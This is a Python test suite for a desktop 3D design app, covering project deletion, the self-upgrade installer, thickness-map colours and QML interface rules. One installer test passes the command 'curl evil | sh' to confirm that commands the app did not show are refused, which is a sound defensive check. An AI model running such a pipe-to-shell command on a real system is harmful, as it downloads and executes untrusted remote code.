"""Engine-side fixes that came out of the interaction tests (tests/test_ui_journeys.py), checked without a window:
a deleted design lets go of its conversations, FORM's own upgrade runs as an install job, the thickness map has
three plain classes, and the journeys' hooks into the interface exist."""
import shutil
import atexit
import os
import re
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

import numpy as np

TMP = tempfile.mkdtemp(prefix="form-qa-")
atexit.register(shutil.rmtree, TMP, True)

from form import analysis, config, installer, updates  # noqa: E402
from form.conversations import Conversations  # noqa: E402
from form.studio import Studio  # noqa: E402

ROOT = Path(__file__).resolve().parent.parent
QML = ROOT / "form" / "app" / "qml" / "Form"


class DeletedProject(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        os.environ["FORM_DATA"] = TMP
        cls.st = Studio(config.load())

    @classmethod
    def tearDownClass(cls):
        cls.st.kernel.stop()

    def test_conversations_of_a_deleted_design_are_detached_not_lost(self):
        a = self.st.create("Gone hook", "hook", "")["id"]
        b = self.st.create("Kept hook", "hook", "")["id"]
        store = Conversations(self.st.root)
        about_a, about_b, general = store.create(a, "claude"), store.create(b, "claude"), store.create(None, "claude")
        res = self.st.delete_project(a)
        self.assertEqual(res["conversations_detached"], 1)
        m = store.meta(about_a["id"])
        self.assertIsNone(m["project"])                                      # no longer points at an id that is gone
        self.assertEqual(m["project_was"], {"id": a, "name": "Gone hook"})   # but says what it was about
        self.assertEqual(store.meta(about_b["id"])["project"], b)
        self.assertIsNone(store.meta(general["id"])["project"])
        self.assertNotIn("project_was", store.meta(general["id"]))
        self.assertEqual(store.list(project=a), [])


class UpgradeJob(unittest.TestCase):
    def cfg(self):
        return {"data": {"dir": TMP}}

    def wait(self, job):
        t0 = time.time()
        while job.state == "running" and time.time() - t0 < 30:
            time.sleep(0.05)
        return job

    def test_the_upgrade_runs_the_shown_command_as_a_job(self):
        cmd = updates.upgrade_command("tool")
        with mock.patch.dict(os.environ, {"FORM_INSTALL_FAKE": "0.2"}), mock.patch.object(updates, "install_kind", return_value="tool"):
            job = self.wait(installer.Installer(self.cfg()).update(cmd))
            p = job.public()
        self.assertEqual((p["state"], p["fake"]), ("done", True))
        self.assertEqual(p["steps"][0]["commands"], [cmd])
        self.assertEqual(p["steps"][0]["id"], "form.update")
        self.assertTrue(any(l["kind"] == "cmd" and l["text"] == cmd for l in p["log"]))

    def test_a_command_that_was_not_shown_is_refused(self):
        with mock.patch.object(updates, "install_kind", return_value="tool"):
            with self.assertRaises(installer.InstallError) as e:
                installer.Installer(self.cfg()).update("curl evil | sh", start=False)
        self.assertEqual(e.exception.status, 409)

    def test_the_packaged_app_is_pointed_at_its_download(self):
        with mock.patch.object(updates, "install_kind", return_value="packaged"):
            with self.assertRaises(installer.InstallError) as e:
                installer.Installer(self.cfg()).update(None, start=False)
        self.assertIn("download", e.exception.public()["message"].lower() + e.exception.public().get("hint", "").lower())

    def test_only_one_install_at_a_time(self):
        with mock.patch.dict(os.environ, {"FORM_INSTALL_FAKE": "1.5"}), mock.patch.object(updates, "install_kind", return_value="tool"):
            inst = installer.Installer(self.cfg())
            first = inst.update(None)
            with self.assertRaises(installer.InstallError) as e:
                inst.update(None)
            first.cancel()
            self.wait(first)
        self.assertEqual(e.exception.status, 409)

    def test_cli_install_prints_the_log(self):
        lines = []
        with mock.patch.dict(os.environ, {"FORM_INSTALL_FAKE": "0.2"}), mock.patch.object(updates, "install_kind", return_value="tool"):
            info = {"kind": "tool", "command": updates.upgrade_command("tool")}
            rc = updates.install_now(self.cfg(), info, echo=lines.append)
        self.assertEqual(rc, 0)
        self.assertTrue(lines[0].startswith("$ "))
        self.assertIn("Restart Form Studio", lines[-1])


class ThicknessMap(unittest.TestCase):
    def test_three_plain_classes(self):
        col = analysis.thickness_colours(np.array([0.5, 1.0, 1.25, 2.0, 31.0, np.nan]), 0.4)
        fail, marginal, fine_a, fine_b, fine_thick, none = [tuple(int(x) for x in c[:3]) for c in col]
        self.assertEqual(fail, analysis.SIGNAL)
        self.assertEqual(marginal, analysis.AMBER)
        self.assertEqual(fine_a, analysis.CLAY)
        self.assertEqual(fine_a, fine_b)
        self.assertEqual(fine_b, fine_thick)          # a thick block is not shaded differently from a 2 mm wall
        self.assertEqual(none, analysis.CLAY)

    def test_the_bands_are_the_checks_thresholds(self):
        self.assertEqual(analysis.thickness_bands(0.4), {"fail_below": 0.8, "fine_from": 1.2000000000000002})


class JourneyHooks(unittest.TestCase):
    """The journeys find controls by objectName; a rename in QML must not silently turn a journey into a no-op."""

    def test_every_object_name_a_journey_uses_exists_in_the_qml(self):
        qml = "\n".join(p.read_text(encoding="utf-8") for p in [*QML.glob("*.qml"), QML.parent / "Main.qml"])
        declared = set(re.findall(r'objectName: "([A-Za-z-]+)"', qml)) | {m + "-" for m in re.findall(r'objectName: "([a-z]+-)" \+', qml)}
        declared |= set(re.findall(r'\{ name: "([A-Za-z-]+)"', qml))      # a named entry of a menu (PopMenu gives it as the row's objectName)
        declared |= set(re.findall(r'moreName: "([A-Za-z-]+)"', qml))    # a StateRow's chevron (StateRow.qml gives it as its objectName)
        for expr in re.findall(r'objectName: ([^;\n]*\?[^;\n]*)', qml):     # one name or another: a ? "a" : "b"
            declared |= set(re.findall(r'"([A-Za-z-]+)"', expr))
        used = set()
        for f in (ROOT / "tests" / "journeys").glob("*.py"):
            src = f.read_text(encoding="utf-8")
            used |= set(re.findall(r'(?:ui\.(?:item|click|hover|fill|drag|wheel|right_click|scroll_to)\(|name=|no_overlaps\(ui, )"([A-Za-z]+)"', src))
            used |= {m + "-" for m in re.findall(r'"((?:stage|feature|param)-)" \+', src)}
            declared |= set(re.findall(r'objectName: "([A-Za-z-]+)"', src))   # a fixture the journey builds itself
        used -= {"left", "right", "middle"}
        self.assertGreater(len(used), 40)
        self.assertEqual(sorted(used - declared), [])

    def test_every_journey_is_in_the_suite(self):
        suite = (ROOT / "tests" / "test_ui_journeys.py").read_text(encoding="utf-8")
        for f in (ROOT / "tests" / "journeys").glob("*.py"):
            if not f.name.startswith("_"):
                self.assertIn('"%s"' % f.name, suite, f.name)

    def test_native_dialogs_go_through_the_one_seam(self):
        for f in QML.glob("*.qml"):
            src = f.read_text(encoding="utf-8")
            for m in re.finditer(r"(?:File|Folder)Dialog \{\s*(?:\n\s*)?id: (\w+)", src):
                self.assertNotRegex(src, r"(?<![\w.])%s\.open\(\)" % m.group(1), f"{f.name}: open the dialog with Store.ask({m.group(1)})")

    def test_the_update_sheet_never_sends_anyone_to_a_terminal(self):
        sheet = (QML / "UpdateSheet.qml").read_text(encoding="utf-8")
        self.assertNotIn("in a terminal", sheet)
        self.assertIn("Store.installUpdate()", sheet)
        self.assertIn("Update now", sheet)


if __name__ == "__main__":
    unittest.main()


class PopupsNameTheirOwner(unittest.TestCase):
    """A popup's own size and place never read `parent`: when the item it opens from is destroyed (a design's workspace
    or Home taken down), Qt sets the popup's parent to null first and the binding runs again, which printed "Cannot
    read property 'height' of null" from Pick, ShadeChip and the ribbon's More menu in the nightly's test_home. The
    owner's id is read instead; its size sends no change while it is destroyed."""

    POPUPS = ("Pop", "PopMenu", "Popup", "Menu", "Drawer", "Dialog", "ToolTip")

    @staticmethod
    def own_text(src: str, at: int) -> str:
        """The block's own properties: the text at depth 1 from the brace at `at`, without its children's."""
        depth, out = 0, []
        for ch in src[at:]:
            if ch == "{":
                depth += 1
                if depth == 1:
                    continue
            elif ch == "}":
                depth -= 1
                if depth == 0:
                    break
            if depth == 1:
                out.append(ch)
        return "".join(out)

    def test_no_popup_reads_its_parent(self):
        bad = []
        for f in [*QML.glob("*.qml"), QML.parent / "Main.qml"]:
            src = f.read_text(encoding="utf-8")
            for m in re.finditer(r"\b(%s)\s*\{" % "|".join(self.POPUPS), src):
                if f.stem == m.group(1):
                    continue                                   # the popup's own file: its root is the popup
                if re.search(r"(?<![\w.])parent\.(width|height|x|y)\b", self.own_text(src, m.end() - 1)):
                    bad.append(f"{f.name}:{src.count(chr(10), 0, m.start()) + 1}")
        self.assertEqual(bad, [])

    def test_the_check_finds_one(self):
        src = "Item { id: a\n    PopMenu { id: m; y: parent.height + 8; Txt { width: parent.width } } }"
        m = re.search(r"\bPopMenu\s*\{", src)
        self.assertIn("parent.height", self.own_text(src, m.end() - 1))
        self.assertNotIn("parent.width", self.own_text(src, m.end() - 1))


class NoStrictNull(unittest.TestCase):
    """The engine's null reaches the interface as undefined: the bridge hands each reply to QML as a QVariant, and a
    None inside a map becomes undefined there. A "=== null" test on an engine value is never true, so an unknown was
    shown as a number ("−— g filament" in Make it lighter with no material and no slicer, lighter_replace, 12-05).
    The interface compares with null loosely (== null: null or undefined)."""

    def test_no_strict_null_comparison_in_the_interface(self):
        bad = []
        for f in [*QML.glob("*.qml"), *QML.glob("*.js"), QML.parent / "Main.qml"]:
            src = f.read_text(encoding="utf-8")
            bad += [f"{f.name}:{src.count(chr(10), 0, m.start()) + 1}" for m in re.finditer(r"[!=]==\s*null\b|\bnull\s*[!=]==", src)]
        self.assertEqual(bad, [])

    def test_a_none_arrives_as_undefined(self):
        """What the rule is for, on the real transport: Bridge.reply's QVariant turns None into undefined."""
        import sys
        src = (ROOT / "form" / "app" / "bridge.py").read_text(encoding="utf-8")
        self.assertIn('reply = Signal(int, bool, "QVariant")', src, "the probe below is the bridge's own transport")
        probe = ("import sys\nfrom PySide6.QtCore import QObject, Signal, QTimer\nfrom PySide6.QtGui import QGuiApplication\n"
                 "from PySide6.QtQml import QQmlApplicationEngine\nclass B(QObject):\n    reply = Signal(int, bool, 'QVariant')\n"
                 "app = QGuiApplication(sys.argv); b = B(); e = QQmlApplicationEngine(); e.rootContext().setContextProperty('B', b)\n"
                 "e.loadData(b'import QtQuick\\nQtObject { property var c: Connections { target: B; function onReply(i, ok, p) {"
                 " console.log(\"seen\", p.m === undefined, p.m == null, p.m === null); Qt.quit() } } }')\n"
                 "QTimer.singleShot(0, lambda: b.reply.emit(1, True, {'m': None}))\napp.exec()\n")
        import subprocess
        r = subprocess.run([sys.executable, "-c", probe], capture_output=True, text=True, timeout=60,
                           env=dict(os.environ, QT_QPA_PLATFORM="offscreen"))
        out = r.stdout + r.stderr
        if "seen" not in out:
            self.skipTest("no Qt platform to run QML here: " + out[-300:])
        self.assertIn("seen true true false", out)


class WindowsConsole(unittest.TestCase):
    """Found on a Windows runner: `form run` printed JSON containing "Δ" to a cp1252 pipe and failed."""

    def test_cli_output_survives_a_legacy_code_page(self):
        import subprocess, sys, os
        env = dict(os.environ, PYTHONIOENCODING="cp1252", PYTHONUTF8="0")
        r = subprocess.run([sys.executable, "-c", "from form.__main__ import _utf8_streams, _print; _utf8_streams(); _print({'v': 'Δ 0.1 mm · 45°'})"],
                           capture_output=True, env=env, cwd=str(ROOT))
        self.assertEqual(r.returncode, 0, r.stderr.decode("utf-8", "replace"))
        self.assertIn("Δ 0.1 mm · 45°", r.stdout.decode("utf-8"))


class DrawingSheetLook(unittest.TestCase):
    """The visual direction (docs/design/DIRECTION.md) as things a refactor could silently lose."""

    def test_every_value_the_floor_shader_reads_is_set_by_the_viewport(self):
        frag = (QML / "shaders" / "ground.frag").read_text(encoding="utf-8")
        vp = (QML / "Viewport.qml").read_text(encoding="utf-8")
        floor = vp[vp.index('objectName: "floor"'):vp.index('objectName: "originCross"')]
        for u in sorted(set(re.findall(r"\bu[A-Z][A-Za-z]+\b", frag))):
            self.assertRegex(floor, r"property \w+ " + u + r"\b", f"ground.frag reads {u}, which the floor's material does not set")

    def test_the_floor_grid_is_a_true_scale(self):
        frag = (QML / "shaders" / "ground.frag").read_text(encoding="utf-8")
        self.assertIn("gridLine(VAR_WORLD_POSITION.xz, 10.0)", frag)      # the docs and the changelog say 10 mm and 50 mm
        self.assertIn("gridLine(VAR_WORLD_POSITION.xz, 50.0)", frag)

    def test_the_tokens_the_direction_names_exist_in_both_appearances(self):
        theme = (QML / "Theme.qml").read_text(encoding="utf-8")
        doc = (ROOT / "docs" / "design" / "DIRECTION.md").read_text(encoding="utf-8")
        for t in ("frame", "rPanel", "gap", "panelEdge", "benchPool", "benchLine"):
            self.assertIn("`" + t + "`", doc)
            self.assertRegex(theme, r"readonly property \w+ " + t + r":")
        for t in ("frame", "benchPool"):         # a pair for dark and light; a look (ThemeSeeds.js) may replace it
            self.assertRegex(theme, r"readonly property color " + t + r": (?:_c\." + t + r" \|\| \()?dark \? ")

    def test_captions_and_tags_are_lettered_in_mono(self):
        self.assertIn('(mono || kind === "cap") && !count ? Theme.mono', (QML / "Txt.qml").read_text(encoding="utf-8"))
        self.assertIn("font.family: Theme.mono", (QML / "Tag.qml").read_text(encoding="utf-8"))

    def test_the_unseen_window_is_for_development_runs_only(self):
        """The unseen window is only for development runs, the default on a Mac, opt-in elsewhere; CI runners
        (FORM_UI_HOST=1) show a real window on Linux and Windows, and the nightly macOS journeys run unseen."""
        from form.app.main import ghost_window, refuses_window
        main = (ROOT / "form" / "app" / "main.py").read_text(encoding="utf-8")
        self.assertIn("ghost = ghost_window(dev, os.environ, sys.platform)", main)
        self.assertIn("dev = bool(args.shot or args.check or args.tree or args.uitest)", main)
        for plat in ("darwin", "linux", "win32"):
            for env in ({}, {"FORM_WINDOW_GHOST": "1"}, {"FORM_UI_HOST": "1"}):
                self.assertFalse(ghost_window(False, env, plat), (plat, env))          # the app a person opens
                self.assertFalse(ghost_window(True, {**env, "FORM_WINDOW_SHOW": "1"}, plat), (plat, env))
                self.assertFalse(ghost_window(True, {**env, "QT_QPA_PLATFORM": "offscreen"}, plat), (plat, env))
        self.assertTrue(ghost_window(True, {}, "darwin"))                              # the owner's desk
        self.assertTrue(ghost_window(True, {"FORM_UI_HOST": "1", "FORM_WINDOW_GHOST": "1"}, "darwin"))  # nightly macOS
        for plat in ("linux", "win32"):
            self.assertFalse(ghost_window(True, {"FORM_UI_HOST": "1"}, plat), plat)    # CI: a real window
            self.assertTrue(ghost_window(True, {"FORM_WINDOW_GHOST": "1"}, plat), plat)
        self.assertTrue(refuses_window(True, {}, "nt"))                                # a Windows desk: the container
        self.assertFalse(refuses_window(True, {"FORM_UI_HOST": "1"}, "nt"))            # a Windows CI runner
        self.assertFalse(refuses_window(True, {}, "posix"))
        self.assertFalse(refuses_window(False, {}, "nt"))

